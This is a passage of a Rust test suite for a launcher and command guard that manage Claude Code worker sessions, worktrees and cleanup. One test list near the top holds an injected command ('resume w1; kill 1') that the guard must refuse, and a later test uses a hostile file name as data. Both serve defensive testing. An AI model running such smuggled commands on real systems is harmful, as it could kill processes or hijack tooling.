        "scripts/router-worker.sh resume \"w1\"",
        "scripts/router-worker.sh resume w1; kill 1",
        "scripts/router-worker.sh status w1 w2",
        "scripts/router-worker.sh status --all",
        "scripts/router-worker.sh status /tmp/x",
        "scripts/router-worker.sh statusx",
        "ROUTER_NOW=1 scripts/router-worker.sh status",
    ] {
        assert!(bash(no).is_some(), "guard allowed {no:?}");
    }
}

/// E-WSANDBOX.W5 (owner rulings 2026-11-26 and the plan's rulings of 2026-11-28): the reuse rules are
/// stated once, in the keel-router skill, by the ceiling keys and never their numbers; a fix goes to
/// its author under the ceiling and fresh past it unless the owner says otherwise; not resuming a
/// reviewer is an instruction; the old 'fresh worker' fix row is gone; project-router and router.md
/// name the two new shapes; worker-ops names what status prints.
#[test]
fn the_reuse_rules_are_stated_once_by_their_keys() {
    let read = |p: &str| std::fs::read_to_string(root().join(p)).unwrap();
    for f in ["SKILL.md", "references/worker-ops.md", "references/checklists.md"] {
        assert_eq!(read(&format!("skills/keel-router/{f}")), read(&format!(".claude/skills/keel-router/{f}")), "the two keel-router copies of {f} differ");
    }
    let skill = read("skills/keel-router/SKILL.md");
    let flat = skill.split_whitespace().collect::<Vec<_>>().join(" ");
    for said in [
        "reuse_max_context_cold",
        "reuse_max_context_warm",
        "<launcher> resume <name>",
        "<launcher> status",
        "do not resume a reviewer",
        "unless the owner says otherwise",
    ] {
        assert!(flat.contains(said), "keel-router SKILL.md does not state {said:?}");
    }
    assert!(!flat.contains("fix round (fresh worker, new tip, re-gate)"), "the review table still sends every fix fresh");
    let numbers = regex::Regex::new(r"\b(200000|400000|200,000|400,000|200k|400k)\b").unwrap();
    for doc in [
        "skills/keel-router/SKILL.md",
        "skills/keel-router/references/worker-ops.md",
        "skills/keel-router/references/checklists.md",
        ".claude/skills/project-router/SKILL.md",
    ] {
        let text = read(doc);
        assert!(!numbers.is_match(&text), "{doc} writes a ceiling instead of its key: {:?}", numbers.find(&text));
    }
    assert!(read("skills/keel-router/references/checklists.md").contains("reuse rule"), "checklists do not point at the reuse rule");
    let ops = read("skills/keel-router/references/worker-ops.md");
    for said in ["STATUS name=", "RESUMED name=", "fits="] {
        assert!(ops.contains(said), "worker-ops does not name {said:?}");
    }
    let project_router = read(".claude/skills/project-router/SKILL.md");
    for said in ["scripts/router-worker.sh resume <name>", "scripts/router-worker.sh status"] {
        assert!(project_router.contains(said), "project-router does not name {said:?}");
    }
    // E-WSANDBOX.W7 G2 (owner, 2026-11-28): router.md lists no shapes and points to the guard and UC-ROUTE-6,
    // so resume and status are pinned in UC-ROUTE-6
    let uc = read("docs/use-cases/router.yaml").split_whitespace().collect::<Vec<_>>().join(" ");
    assert!(uc.contains("`resume <name>`") && uc.contains("`status [<name>]`"), "UC-ROUTE-6 omits resume or status");
}

/// E-WSANDBOX.W5 review round 1 (blocker): Claude Code writes a synthetic assistant record for an API
/// error (model `<synthetic>`, `isApiErrorMessage`, all-zero usage); it is not the worker's context, so
/// status reads the last real record.
#[test]
fn status_skips_synthetic_api_error_records() {
    let l = launcher();
    let now = [("ROUTER_NOW", "1800000000")];
    let (ok, out) = l.run(&["spawn", "f", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]);
    assert!(ok, "{out}");
    let f = field(&out, "session=").to_string();
    let synthetic = |ts: &str| {
        serde_json::json!({"type": "assistant", "isSidechain": false, "isApiErrorMessage": true, "timestamp": ts,
            "message": {"model": "<synthetic>", "role": "assistant", "content": [{"type": "text", "text": "API Error: 429 rate_limit"}],
                "usage": {"input_tokens": 0, "cache_creation_input_tokens": 0, "cache_read_input_tokens": 0, "output_tokens": 0}}})
        .to_string()
    };
    write_transcript(&l, &l.wt, &f, &[usage("2027-01-15T07:30:00Z", 2, 1000, 180000, "1h", false), synthetic("2027-01-15T07:58:00Z")]);
    let (ok, out) = l.run_env(&["status", "f"], &now);
    assert!(ok, "{out}");
    assert_eq!(
        out.trim_end(),
        format!("STATUS name=f state=idle session={f} context=181002 peak=181002 idle=30m cache=warm ttl=1h cold-max=200000 warm-max=400000 fits=yes")
    );
    write_transcript(&l, &l.wt, &f, &[synthetic("2027-01-15T07:58:00Z")]);
    let (ok, out) = l.run_env(&["status", "f"], &now);
    assert!(ok && out.trim_end().ends_with(&format!("session={f} usage=none")), "{out}");
}

/// E-WSANDBOX.W5 review round 1: resume and status find a session's transcript by its id in any project
/// dir, as the watchdog does (no re-encoding of the worktree path); and a run dir missing one of its files is refused by that file's
/// name, before any start (each record is read on its own line, so set -e stops on the first missing).
#[test]
fn resume_finds_the_transcript_by_session_id_and_names_a_missing_run_file() {
    let l = launcher();
    assert!(l.run(&["spawn", "s1", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
    let sid = field(&l.run(&["status", "s1"]).1, "session=").to_string();
    l.stop("s1");
    let dir = l.state.join("home/.claude/projects/-p");
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(dir.join(format!("{sid}.jsonl")), usage("2027-01-15T07:00:05Z", 3, 30000, 0, "1h", false) + "\n").unwrap();
    let (ok, out) = l.run_env(&["status", "s1"], &[("ROUTER_NOW", "1800000000")]);
    assert!(ok && out.contains(&format!("session={sid} context=30003 ")), "status reads the transcript in any project dir: {out}");
    let (ok, out) = l.run(&["resume", "s1"]);
    assert!(ok && out.starts_with("RESUMED name=s1 "), "{out}");
    l.stop("s1");

    let before = l.starts("s1");
    let run = runs_of(&l, "s1", "resume")[0].clone();
    std::fs::set_permissions(&run, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    std::fs::remove_file(run.join("effort")).unwrap();
    let (ok, out) = l.run(&["resume", "s1"]);
    assert!(!ok && out.contains("lacks its effort file"), "{out}");
    assert_eq!(l.starts("s1"), before);
}

/// E-WSANDBOX.W5 review round 1: the guard's resume and status shapes repeat the launcher's one name
/// rule (valid_name); this ties the two, so a change to either fails here.
#[test]
fn the_guards_worker_name_is_the_launchers_name_rule() {
    let launcher = std::fs::read_to_string(root().join("scripts/router-worker.sh")).unwrap();
    let guard = std::fs::read_to_string(root().join("scripts/router-guard.jq")).unwrap();
    let rule = regex::Regex::new(r"(?m)^name_ok\(\) \{ expr .\$1. : '\^(.+)\$' >/dev/null; \}$").unwrap();
    let rule = rule.captures(&launcher).expect("the launcher's name_ok rule")[1].replace(r"\{", "{").replace(r"\}", "}");
    for shape in ["resume ", "status( "] {
        let at = guard.find(&format!("scripts/router-worker\\\\.sh {shape}")).unwrap_or_else(|| panic!("no {shape} shape in the guard"));
        let tail = &guard[at + "scripts/router-worker\\\\.sh ".len() + shape.len()..];
        assert!(tail.starts_with(&rule), "the guard's {shape:?} name is not the launcher's rule {rule:?}: {}", &tail[..60]);
    }
}

/// E-WSANDBOX.W5 independent review round 1: no text sends an unlisted or stopped worker straight to a
/// fresh one past "Reuse or fresh" (the WAKE step, the retire rule, lesson C13); rule 4 names every
/// refusal; worker-ops documents status's state word, the skipped synthetic record, usage=unreadable,
/// and resume's limits (a run with no session, a crashed worker still listed: R56).
#[test]
fn an_unlisted_or_stopped_worker_goes_through_reuse_or_fresh() {
    let read = |p: &str| std::fs::read_to_string(root().join(p)).unwrap();
    let flat = |p: &str| read(p).split_whitespace().collect::<Vec<_>>().join(" ");
    let ops = flat("skills/keel-router/references/worker-ops.md");
    assert!(ops.contains("not listed unasked → SKILL.md \"Reuse or fresh\""), "worker-ops' WAKE step bypasses the reuse rule");
    for said in ["usage=unreadable", "synthetic API-error record", "a blocked one such as `waiting`", "records none", "R56"] {
        assert!(ops.contains(said), "worker-ops does not document {said:?}");
    }
    let skill = flat("skills/keel-router/SKILL.md");
    assert!(!skill.contains("Never stop uncommitted work; hand it to a fresh worker"), "SKILL.md's retire rule bypasses the reuse rule");
    assert!(skill.contains("comes back by \"Reuse or fresh\""), "SKILL.md's retire rule does not point at the reuse rule");
    assert!(skill.contains("unlinked or without the worker persona, a model, effort or mode"), "rule 4 omits a refusal");
    let lessons = flat("skills/keel-router/references/lessons.md");
    assert!(!lessons.contains("spawns a fresh one for an unlisted one"), "lesson C13 bypasses the reuse rule");
    assert!(lessons.contains("\"Reuse or fresh\""), "lesson C13 does not point at the reuse rule");
}

// ---- E-WSANDBOX.W7 review round 1 (cr FAIL: 2 blockers, 2 importants; independent review HIGH) ----

/// Blocker :370: only the branch's own --no-ff merge into its base counts as merged (DEC-45). A fresh
/// branch cut at the epic tip T is a parent of a sibling's back-merge X(sib, T), which lies on T..epic
/// once the epic merges the sibling as Y(T, X); it is not merged, and its live worker is never told to stop.
#[test]
fn watchdog_close_ignores_a_fresh_branch_a_sibling_back_merged() {
    let l = watchdog_launcher();
    let home = TempDir::new().unwrap();
    let h = home.path();
    let sib = wu_worktree(&l, "sib");
    wu_worktree(&l, "done");
    let into_epic = |b: &str| {
        git(&l.main, &["checkout", "-q", "epic/E-X"]);
        git(&l.main, &["merge", "-q", "--no-ff", "-m", b, &format!("wu/E-X/{b}")]);
        git(&l.main, &["checkout", "-q", "main"]);
    };
    into_epic("done");
    let (ok, out) = l.run(&["worktree", "add", "wu/E-X/fresh"]);
    assert!(ok, "{out}");
    let fresh = PathBuf::from(field(&out, "path="));
    git(&sib, &["merge", "-q", "--no-ff", "-m", "back-merge the epic", "epic/E-X"]);
    into_epic("sib");
    let mut rows = l.sessions();
    let mut w = worker_row(&l, h, "e-x-fresh", &sid(21), serde_json::json!({"status": "busy"}), Some(1), &[]);
    w["cwd"] = fresh.to_str().unwrap().into();
    rows.push(w);
    l.set_sessions(&rows);
    let out = facts(&l, h);
    let mut close: Vec<&str> = out.lines().skip_while(|l| *l != "Close:").skip(1).collect();
    close.sort();
    assert_eq!(
        close,
        [
            "wu/E-X/done: merged into epic/E-X, no worker - worktree remove wu/E-X/done",
            "wu/E-X/sib: merged into epic/E-X, no worker - worktree remove wu/E-X/sib"
        ],
        "{out}"
    );
    assert!(!out.contains("wu/E-X/fresh:") && !out.contains("stop e-x-fresh"), "a fresh branch read as merged: {out}");
}

/// Blocker :646: prune reads the run dirs once. With every run dir's session gone it costs one pass, not
/// a walk of every run dir per session (about D squared forks: minutes on a real router's 563 run dirs).
#[test]
fn prune_reads_the_run_dirs_once() {
    let l = launcher();
    let runs = l.main.join(".router/runs");
    let n = 120;
    for i in 0..n {
        let r = runs.join(format!("w{i}-20261128000000-{i}-spawn"));
        std::fs::create_dir_all(&r).unwrap();
        let copy = l.wt.join(format!(".router-brief.a{i:05}"));
        std::fs::create_dir_all(&copy).unwrap();
        std::fs::write(r.join("session"), format!("{}\n", sid(1000 + i))).unwrap();
        std::fs::write(r.join("name"), format!("w{i}\n")).unwrap();
        std::fs::write(r.join("worktree"), format!("{}\n", l.wt.display())).unwrap();
        std::fs::write(r.join("brief-copy"), format!("{}\n", copy.display())).unwrap();
    }
    let t0 = Instant::now();
    let (ok, out) = l.run(&["prune"]);
    let took = t0.elapsed();
    assert!(ok && out == format!("PRUNED worktrees=0 briefs={n} locks=0\n"), "{out}");
    assert!(brief_copies(&l.wt).is_empty());
    assert!(took < Duration::from_secs(15), "prune took {took:?} over {n} run dirs");
}

/// Important :649: a session list prune cannot read (not an array, a banner before it) stops prune before
/// it cleans anything, as every other mode stops (nolist); it never reads as "no session listed".
#[test]
fn prune_stops_on_a_session_list_it_cannot_read() {
    let l = launcher();
    assert!(l.run(&["spawn", "live", l.wt.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
    let rows = std::fs::read_to_string(l.state.join("sessions.json")).unwrap();
    for bad in ["{\"error\": \"supervisor down\"}".to_string(), format!("Claude Code is updating\n{rows}")] {
        std::fs::write(l.state.join("sessions.json"), &bad).unwrap();
        let (ok, out) = l.run(&["prune"]);
        assert!(!ok && out.contains("cannot list sessions"), "{bad}: {out}");
        assert_eq!(brief_copies(&l.wt).len(), 1, "{bad}: prune deleted a live worker's brief");
    }
}

/// Important :642: prune globs the run dirs before it reads the session list, so a worker that starts and
/// seals its run dir right after the list was read is not taken for a gone one.
#[test]
fn prune_never_takes_a_worker_started_after_its_list_for_a_gone_one() {
    let l = launcher();
    let r = l.main.join(".router/runs/late-20261128000000-1-spawn");
    let copy = l.wt.join(".router-brief.late01");
    let s = sid(77);
    let script = format!(
        "mkdir -p '{r}' '{copy}'\nprintf '%s\\n' '{s}' > '{r}/session'\nprintf '%s\\n' late > '{r}/name'\nprintf '%s\\n' '{wt}' > '{r}/worktree'\nprintf '%s\\n' '{copy}' > '{r}/brief-copy'\njq --arg s '{s}' --arg c '{wt}' '. + [{{id: \"late0\", sessionId: $s, name: \"late\", cwd: $c, kind: \"background\", status: \"busy\"}}]' \"$STUB_STATE/sessions.json\" > \"$STUB_STATE/s.tmp\" && mv \"$STUB_STATE/s.tmp\" \"$STUB_STATE/sessions.json\"\n",
        r = r.display(),
        copy = copy.display(),
        wt = l.wt.display()
    );
    std::fs::write(l.state.join("after-agents"), script).unwrap();
    let (ok, out) = l.run(&["prune"]);
    assert!(ok, "{out}");
    assert!(!l.state.join("after-agents").exists(), "the stub never listed sessions");
    assert!(r.join("session").exists() && copy.is_dir(), "prune deleted the brief of a worker that started after its list: {out}");
}

/// Independent review HIGH: a worker listed only as `state: working` is busy (as the watchdog reads it),
/// so stop gives it the busy wait and then leaves it to the owner (Q2, owner 2026-11-28); C9 stops only a
/// dead worker.
#[test]
fn stop_holds_a_worker_listed_only_as_working() {
    let l = launcher();
    let wt = l.wt.to_str().unwrap();
    l.set_sessions(&[serde_json::json!({"id": "w0", "sessionId": "w0-x", "name": "w", "cwd": wt, "kind": "background", "state": "working"})]);
    let path = l.fast_path();
    let (ok, out) = l.run_env(&["stop", "w"], &[("PATH", &path)]);
    assert!(
        !ok && out.contains("worker w is still busy (quiet ?m): stopping it would cut its turn; override after the checks below, or ask the owner"),
        "{out}"
    );
    assert!(calls(&l.state).iter().all(|(_, c)| c[0] == "agents"), "stop closed a working worker");
}

/// E-WTCOPY.W1: a stub `pnpm` and a stub `cargo` in `<state>/bin`, each appending one line per call to
/// `<state>/<name>.log`: `<cwd> | <args> | store=<pnpm_config_store_dir> | wt=<yes when the new worktree
/// exists>`. pnpm writes a file named after its cwd into the store it was given; it fails while
/// `<state>/pnpm-fail` exists. `cargo clean` removes `target/` (--manifest-path's folder).
fn wtcopy_stubs(l: &Launcher, wt: &Path) -> String {
    let bin = l.state.join("bin");
    std::fs::create_dir_all(&bin).unwrap();
    let log = |n: &str| {
        format!(
        "#!/bin/sh\nw=no; [ ! -e '{}' ] || w=yes\nprintf '%s | %s | store=%s | wt=%s\\n' \"$PWD\" \"$*\" \"${{pnpm_config_store_dir-}}\" \"$w\" >> \"$STUB_STATE/{n}.log\"\n",
        wt.display()
    )
    };
    let pnpm = format!("{}[ ! -e \"$STUB_STATE/pnpm-hang\" ] || {{ sleep 30 & echo $! >> \"$STUB_STATE/hang-pids\"; echo $$ >> \"$STUB_STATE/hang-pids\"; wait; }}\n[ ! -e \"$STUB_STATE/pnpm-fail\" ] || exit 1\n[ -z \"${{pnpm_config_store_dir-}}\" ] || {{ mkdir -p \"$pnpm_config_store_dir\" && echo pkg > \"$pnpm_config_store_dir/$(basename \"$PWD\").pkg\"; }}\n", log("pnpm"));
    let cargo = format!("{}if [ \"$1\" = clean ]; then rm -rf \"$(dirname \"$3\")/target\"; fi\n", log("cargo"));
    for (n, body) in [("pnpm", pnpm), ("cargo", cargo)] {
        std::fs::write(bin.join(n), body).unwrap();
        std::fs::set_permissions(bin.join(n), std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();
    }
    common::path_with(bin)
}

fn stub_log(l: &Launcher, n: &str) -> Vec<String> {
    std::fs::read_to_string(l.state.join(format!("{n}.log"))).unwrap_or_default().lines().map(String::from).collect()
}

#[test]
fn worktree_add_refreshes_the_main_packages_and_the_seed_then_seeds_the_workers_store() {
    let l = launcher();
    let tmp = l.state.join("tmp");
    std::fs::create_dir_all(&tmp).unwrap();
    let tmp = tmp.canonicalize().unwrap();
    std::fs::create_dir_all(l.main.join("app")).unwrap();
    std::fs::write(l.main.join("app/pnpm-lock.yaml"), "lockfileVersion: '9.0'\n").unwrap();
    std::fs::write(l.main.join("app/package.json"), "{}\n").unwrap();
    let wt = l.main.parent().unwrap().join("main-E-X-v");
    let path = wtcopy_stubs(&l, &wt);
    let env = [("PATH", path.as_str()), ("TMPDIR", tmp.to_str().unwrap()), ("pnpm_config_store_dir", "")];

    let (ok, out) = l.run_env(&["worktree", "add", "wu/E-X/v"], &env);
    assert!(ok, "{out}");
    assert_eq!(field(&out, "path="), wt.to_str().unwrap());
    let seed = tmp.join("keel-worker-pnpm-seed");
    let calls = stub_log(&l, "pnpm");
    assert_eq!(calls.len(), 2, "{calls:?}");
    // (7) the main install, then the seed fill in a scratch copy, both before git worktree add
    assert_eq!(calls[0], format!("{} | --dir {}/app install --frozen-lockfile | store= | wt=no", l.main.display(), l.main.display()));
    assert!(
        calls[1].contains(" install --frozen-lockfile --ignore-scripts | ") && calls[1].contains(&format!("store={} | wt=no", seed.display())),
        "{calls:?}"
    );
    assert!(calls[1].contains("/keel-seed-fill."), "{calls:?}");
    assert_eq!(
        std::fs::read_dir(&tmp).unwrap().filter(|e| e.as_ref().unwrap().file_name().to_string_lossy().starts_with("keel-seed-fill.")).count(),
        0,
        "scratch removed"
    );
    // (8) the worker's home store is a copy of the seed, and its own writes never reach the seed
    let sum =
        String::from_utf8(common::cmd("sh").args(["-c", "printf '%s\\n' \"$1\" | cksum | cut -d' ' -f1", "-", wt.to_str().unwrap()]).output().unwrap().stdout)
            .unwrap();
    let store = tmp.join(format!("keel-worker-pnpm-{}/store", sum.trim()));
    let names = |d: &Path| {
        let mut v: Vec<_> = std::fs::read_dir(d).unwrap().map(|e| e.unwrap().file_name()).collect();
        v.sort();
        v
    };
    assert_eq!(names(&store), names(&seed));
    assert!(!names(&seed).is_empty());
    let o = common::cmd("pnpm")
        .args(["--dir", "app", "install", "--frozen-lockfile"])
        .current_dir(&wt)
        .env("PATH", &path)
        .env("STUB_STATE", &l.state)
        .env("pnpm_config_store_dir", &store)
        .output()
        .unwrap();
    assert!(o.status.success());
    assert!(store.join(format!("{}.pkg", wt.file_name().unwrap().to_string_lossy())).exists());
    assert_ne!(names(&store), names(&seed), "the seed is unchanged by the worker's install");
    assert!(stub_log(&l, "cargo").is_empty(), "no target/: nothing cleaned");

    // an unchanged lockfile skips both installs
    std::fs::create_dir_all(l.main.join("app/node_modules")).unwrap(); // what the real install made
    let (ok, out) = l.run_env(&["worktree", "add", "wu/E-X/u"], &env);
    assert!(ok, "{out}");
    assert_eq!(stub_log(&l, "pnpm").len(), 3, "only the worker's own install was added");

    // a failing install and refresh (after a lockfile change) still make the worktree, with one line each
    std::fs::write(l.main.join("app/pnpm-lock.yaml"), "lockfileVersion: '9.0'\n# changed\n").unwrap();
    std::fs::write(l.state.join("pnpm-fail"), "").unwrap();
    let (ok, out) = l.run_env(&["worktree", "add", "wu/E-X/w"], &env);
    assert!(ok, "{out}");
    assert!(out.contains("router-worker: pnpm install in the main checkout failed"), "{out}");
    assert!(out.contains("router-worker: the seed store ") && out.contains(" was not refreshed"), "{out}");
    assert!(PathBuf::from(field(&out, "path=")).is_dir());
}

#[test]
fn worktree_add_cleans_a_main_target_past_ten_thousand_entries_and_leaves_a_small_one() {
    let l = launcher();
    std::fs::write(l.main.join("Cargo.toml"), "[package]\nname = \"x\"\n").unwrap();
    let wt = l.main.parent().unwrap().join("main-E-X-a");
    let path = wtcopy_stubs(&l, &wt);
    let tmp = l.state.join("tmp");
    std::fs::create_dir_all(&tmp).unwrap();
    let env = [("PATH", path.as_str()), ("TMPDIR", tmp.to_str().unwrap()), ("pnpm_config_store_dir", "")];
    // small: left alone
    std::fs::create_dir_all(l.main.join("target/debug")).unwrap();
    for i in 0..50 {
        std::fs::write(l.main.join(format!("target/debug/f{i}")), "").unwrap();
    }
    let (ok, out) = l.run_env(&["worktree", "add", "wu/E-X/a"], &env);
    assert!(ok, "{out}");
    assert!(stub_log(&l, "cargo").is_empty() && l.main.join("target/debug/f0").exists(), "{out}");
    // past the limit: cleaned, then rebuilt in the background
    for i in 50..10_001 {
        std::fs::write(l.main.join(format!("target/debug/f{i}")), "").unwrap();
    }
    let (ok, out) = l.run_env(&["worktree", "add", "wu/E-X/b"], &env);
    assert!(ok, "{out}");
    assert!(out.contains("router-worker: the main's target/ held over 10,000 entries: cleaned; rebuilding it in the background"), "{out}");
    assert!(!l.main.join("target").exists());
    let want = [
        format!("{} | clean --manifest-path {}/Cargo.toml | store= | wt=yes", l.main.display(), l.main.display()),
        format!("{} | test --no-run | store= | wt=yes", l.main.display()),
    ];
    let t = std::time::Instant::now();
    while stub_log(&l, "cargo").len() < 2 && t.elapsed() < std::time::Duration::from_secs(10) {
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    assert_eq!(stub_log(&l, "cargo"), want);
}

#[test]
fn worktree_add_kills_a_hung_pnpm_past_its_bound_and_still_makes_the_worktree() {
    let l = launcher();
    let tmp = l.state.join("tmp");
    std::fs::create_dir_all(&tmp).unwrap();
    std::fs::create_dir_all(l.main.join("app")).unwrap();
    std::fs::write(l.main.join("app/pnpm-lock.yaml"), "lockfileVersion: '9.0'\n").unwrap();
    let wt = l.main.parent().unwrap().join("main-E-X-h");
    let path = wtcopy_stubs(&l, &wt);
    std::fs::write(l.state.join("pnpm-hang"), "").unwrap();
    let env = [("PATH", path.as_str()), ("TMPDIR", tmp.to_str().unwrap()), ("pnpm_config_store_dir", ""), ("KEEL_LAUNCHER_BOUND", "1")];
    let t = Instant::now();
    let (ok, out) = l.run_env(&["worktree", "add", "wu/E-X/h"], &env);
    assert!(ok, "{out}");
    assert!(t.elapsed() < Duration::from_secs(20), "{:?}", t.elapsed());
    assert!(out.contains("router-worker: pnpm install in the main checkout timed out after 1 s; skipped"), "{out}");
    assert!(out.contains("router-worker: the seed store refresh timed out after 1 s; skipped"), "{out}");
    assert!(!out.contains("failed"), "{out}");
    assert!(wt.is_dir());
    let pids = std::fs::read_to_string(l.state.join("hang-pids")).unwrap();
    assert_eq!(pids.lines().count(), 4, "{pids}");
    for p in pids.lines() {
        let alive = common::cmd("kill").args(["-0", p]).output().unwrap().status.success();
        assert!(!alive, "process {p} the launcher started is still running");
    }
}

/// E-CHECKFAST.W4 (G): a launcher run reads the fixture's TMPDIR, never the caller's: a worktree add
/// seeds the new worktree's pnpm home from the seed under the fixture's temp root, so a real seed in
/// the caller's temp folder is never cloned by a test.
#[test]
fn every_launcher_run_takes_the_fixtures_own_temp_root() {
    let l = launcher();
    let tmp = l.state.join("tmp");
    std::fs::create_dir_all(tmp.join("keel-worker-pnpm-seed")).unwrap();
    std::fs::write(tmp.join("keel-worker-pnpm-seed/marker"), "fixture seed\n").unwrap();
    let (ok, out) = l.run(&["worktree", "add", "wu/E-X/w1"]);
    assert!(ok, "{out}");
    let path = PathBuf::from(field(&out, "path="));
    let home = pnpm_home_of(&tmp.canonicalize().unwrap(), &path);
    assert_eq!(
        std::fs::read_to_string(home.join("store/marker")).unwrap_or_default(),
        "fixture seed\n",
        "the add did not seed from the fixture's temp root: {out}"
    );
}

/// E-WTCOPY.W1 review round 1: the launcher's cow() and the post-checkout hook's clone() are one rule
/// (copy-on-write only, reflink then clonefile); a change to one must reach the other.
#[test]
fn the_launchers_cow_is_the_post_checkout_hooks_clone() {
    let body = |text: &str, name: &str| -> String {
        let l = text.lines().find(|l| l.starts_with(&format!("{name}() {{"))).unwrap_or_else(|| panic!("no {name}()"));
        l[name.len()..].to_string()
    };
    let launcher = std::fs::read_to_string(root().join("scripts/router-worker.sh")).unwrap();
    let main = std::fs::read_to_string(root().join("src/main.rs")).unwrap();
    assert_eq!(body(&launcher, "cow"), body(&main, "clone"));
}

/// E-WTCLEAN: the one YAML document of a checked refusal (between "---" and "..."), parsed; its
/// `refusal` mapping. Panics when the output holds none or it does not parse.
fn refusal_block(out: &str) -> yaml_rust2::Yaml {
    let start = out.find("\n---\n").unwrap_or_else(|| panic!("no YAML block in {out}")) + 1;
    let end = start + out[start..].find("\n...\n").unwrap_or_else(|| panic!("no YAML end in {out}")) + 5;
    let docs = yaml_rust2::YamlLoader::load_from_str(&out[start..end]).unwrap_or_else(|e| panic!("{e}: {out}"));
    assert_eq!(docs.len(), 1, "{out}");
    docs[0]["refusal"].clone()
}

/// The refusal's kinds, its check ids, and its override line as launcher arguments.
fn refusal_parts(y: &yaml_rust2::Yaml) -> (Vec<String>, Vec<String>, Vec<String>) {
    let list = y["refused"].as_vec().unwrap_or_else(|| panic!("no refused list: {y:?}"));
    let kinds = list.iter().map(|r| r["kind"].as_str().unwrap().to_string()).collect();
    let ids = list.iter().flat_map(|r| r["checks"].as_vec().unwrap().iter().map(|c| c["id"].as_str().unwrap().to_string())).collect();
    let line = y["override"].as_str().unwrap();
    let args = line.strip_prefix("scripts/router-worker.sh ").unwrap_or_else(|| panic!("{line}")).split(' ').map(String::from).collect();
    (kinds, ids, args)
}

/// E-WTCLEAN (owner, 2026-11-29, option B): a session in the worktree, uncommitted work and an
/// unmerged branch each refuse worktree remove with one parsing YAML block - kind, facts, checks, a
/// code, the exact override line - and that line acts; a stale code or ids that are not exactly the
/// block's are refused with a fresh block and change nothing.
#[test]
fn worktree_remove_refusals_print_a_yaml_checklist_and_only_its_exact_override_passes() {
    let l = launcher();
    let b = "wu/E-X/w1-a";
    let (ok, out) = l.run(&["worktree", "add", b]);
    assert!(ok, "{out}");
    let p = PathBuf::from(field(&out, "path="));
    let run = |a: &[String]| l.run(&a.iter().map(String::as_str).collect::<Vec<_>>());
    let strs = |v: &[&str]| v.iter().map(|x| x.to_string()).collect::<Vec<_>>();

    // one kind at a time: session, then dirty, then unmerged
    assert!(l.run(&["spawn", "n", p.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
    let (ok, out) = l.run(&["worktree", "remove", b]);
    assert!(!ok && out.starts_with(&format!("router-worker: worktree remove {b} refused: a session runs in {}", p.display())), "{out}");
    let y = refusal_block(&out);
    assert_eq!((y["op"].as_str(), y["target"].as_str(), y["path"].as_str()), (Some("worktree remove"), Some(b), p.to_str()));
    let code = y["code"].as_str().unwrap().to_string();
    assert!(code.len() == 8 && code.bytes().all(|c| c.is_ascii_hexdigit() && !c.is_ascii_uppercase()), "{code}");
    let (kinds, ids, args) = refusal_parts(&y);
    assert_eq!((kinds, ids), (strs(&["session"]), strs(&["session-no-router", "session-ended"])));
    assert_eq!(args, strs(&["worktree", "remove", b, "--override", &code, "session-no-router", "session-ended"]));
    let s = &y["refused"][0]["facts"]["sessions"][0];
    assert_eq!((s["name"].as_str(), s["state"].as_str(), s["kind"].as_str(), s["cwd"].as_str()), (Some("n"), Some("idle"), Some("background"), p.to_str()));
    assert!(y["refused"][0]["checks"][1]["verify"].as_str().unwrap().contains("closed worker"));
    l.stop("n");

    std::fs::write(p.join("scratch.txt"), "x\n").unwrap();
    std::fs::write(p.join(".gitignore"), "changed\n").unwrap();
    let (ok, out) = l.run(&["worktree", "remove", b]);
    let y = refusal_block(&out);
    assert!(!ok, "{out}");
    assert_eq!(refusal_parts(&y).0, strs(&["dirty"]));
    let f = &y["refused"][0]["facts"];
    assert_eq!(f["files"].as_vec().unwrap().iter().map(|x| x.as_str().unwrap()).collect::<Vec<_>>(), [" M .gitignore", "?? scratch.txt"], "{out}");
    assert_eq!(f["more"].as_i64(), Some(0));
    git(&p, &["checkout", "-q", "--", ".gitignore"]);
    std::fs::remove_file(p.join("scratch.txt")).unwrap();

    git(&p, &["commit", "-q", "--allow-empty", "-m", "wu work"]);
    let (ok, out) = l.run(&["worktree", "remove", b]);
    let y = refusal_block(&out);
    assert!(!ok, "{out}");
    let (kinds, ids, _) = refusal_parts(&y);
    assert_eq!((kinds, ids), (strs(&["unmerged"]), strs(&["unmerged-landed", "unmerged-unowned"])));
    let f = &y["refused"][0]["facts"];
    assert_eq!((f["base"].as_str(), f["in-main"].as_bool(), f["more"].as_i64()), (Some("epic/E-X"), Some(false), Some(0)));
    let c = f["commits"].as_vec().unwrap();
    assert!(c.len() == 1 && c[0].as_str().unwrap().ends_with(" wu work"), "{out}");

    // all three at once: one block, one code, every id (plan point 8); a hostile file name stays data
    assert!(l.run(&["spawn", "n2", p.to_str().unwrap(), ".router/briefs/b.md", "opus"]).0);
    std::fs::write(p.join("a: \"b\" #{x}"), "x\n").unwrap();
    let (ok, out) = l.run(&["worktree", "remove", b]);
    assert!(!ok && out.contains("refused: a session runs in") && out.contains(", uncommitted changes, branch not merged into epic/E-X;"), "{out}");
    let y = refusal_block(&out);
    let (kinds, ids, args) = refusal_parts(&y);
    assert_eq!(kinds, strs(&["session", "dirty", "unmerged"]));
    assert_eq!(ids.len(), 5);
    assert!(y["refused"][1]["facts"]["files"].as_vec().unwrap().iter().any(|x| x.as_str() == Some("?? \"a: \\\"b\\\" #{x}\"")), "{out}");
    let code = y["code"].as_str().unwrap().to_string();

    // refused, nothing changed: missing, extra, repeated, unknown ids; a 7-hex code
    let with = |ids: &[&str]| {
        let mut a = strs(&["worktree", "remove", b, "--override", &code]);
        a.extend(strs(ids));
        a
    };
    for (bad, why) in [
        (with(&["session-no-router", "session-ended", "dirty-not-needed", "unmerged-landed"]), "its check ids are not exactly".to_string()),
        (
            with(&["session-no-router", "session-ended", "dirty-not-needed", "unmerged-landed", "unmerged-unowned", "busy-stuck"]),
            "its check ids are not exactly".into(),
        ),
        (with(&["busy-reported", "busy-stuck"]), "its check ids are not exactly".into()),
        (with(&["session-no-router", "session-no-router"]), "check id session-no-router given twice".into()),
        (with(&["session-no-router", "nope"]), "unknown check id: nope".into()),
        (strs(&["worktree", "remove", b, "--override", &code[..7], "dirty-not-needed"]), "override code must be 8 lowercase hex characters".into()),
